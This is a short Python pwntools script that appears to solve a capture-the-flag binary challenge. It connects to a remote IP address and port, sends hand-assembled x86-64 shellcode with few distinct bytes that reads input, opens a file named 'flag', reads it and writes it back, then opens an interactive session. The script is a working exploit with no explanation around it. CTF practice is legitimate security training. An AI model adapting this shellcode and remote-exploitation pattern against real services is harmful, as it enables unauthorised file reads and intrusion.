from pwn import *
import time

context.binary = elf = ELF("./dist/pwn")
#conn = process()
#gdb.attach(conn)
conn = remote("139.159.246.128", 60096)

payload = asm('''
xchg r13, rsp
lea rsi, [r13-0x1201]
xor ebx, 0x49
xchg ebx, edx
syscall

xor edi, edi
inc edi
inc edi
xchg edi, eax
lea rdi, [r13-0x1201]
xor ebx, ebx
xchg ebx, esi
xor ebx, ebx
xchg ebx, edx
syscall

xchg edi, eax
xor ebx, ebx
xchg ebx, eax
lea rsi, [r13-0x1201]
xor ebx, ebx
xor ebx, 0x49
xchg ebx, edx
syscall

xor ebx, ebx
inc ebx
xchg ebx, eax
xor edi, edi
inc edi
syscall
''')

print("Uniqueness:", len(set(payload)))
print("Length:", len(payload))

conn.sendline(payload)
time.sleep(1)
conn.sendline(b'flag\0')

conn.interactive()

